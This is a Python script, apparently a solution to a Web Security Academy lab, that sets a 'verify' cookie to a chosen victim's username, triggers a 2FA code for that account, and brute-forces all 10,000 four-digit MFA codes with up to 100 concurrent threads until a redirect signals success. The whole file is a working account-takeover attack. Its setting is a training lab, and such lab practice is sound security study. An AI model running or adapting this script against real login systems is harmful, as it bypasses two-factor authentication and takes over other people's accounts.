import requests
from concurrent.futures import ThreadPoolExecutor
import threading

LAB_URL = input("Lab URL (e.g. https://xxxx.web-security-academy.net): ").strip().rstrip("/")
SESSION_COOKIE = input("Your session cookie value: ").strip()
VICTIM = input("Victim username [carlos]: ").strip() or "carlos"
MAX_WORKERS = input("Max concurrent workers [100]: ").strip()
MAX_WORKERS = int(MAX_WORKERS) if MAX_WORKERS else 100

found = threading.Event()
result = {}
tried = 0
lock = threading.Lock()

session = requests.Session()
session.cookies.set("session", SESSION_COOKIE)
session.cookies.set("verify", VICTIM)

def generate_code_for_victim():
    session.get(f"{LAB_URL}/login2", timeout=5)
    print(f"[+] 2FA code generated for {VICTIM}")

def try_code(code):
    global tried
    if found.is_set():
        return
    mfa_code = f"{code:04d}"
    try:
        r = session.post(f"{LAB_URL}/login2", data={"mfa-code": mfa_code},
                          allow_redirects=False, timeout=5)
        if r.status_code == 302:
            found.set()
            result["code"] = mfa_code
            print(f"\n[✓] Valid code found: {mfa_code}")
    except requests.RequestException:
        pass
    finally:
        with lock:
            tried += 1
            if tried % 500 == 0:
                print(f"[.] {tried}/10000 tried...")

def brute_force():
    print("[+] Starting concurrent brute-force...")
    with ThreadPoolExecutor(max_workers=MAX_WORKERS) as pool:
        pool.map(try_code, range(10000))
    print(f"[✓] mfa-code={result['code']}" if "code" in result else "[-] Not found")

if __name__ == "__main__":
    generate_code_for_victim()
    brute_force()
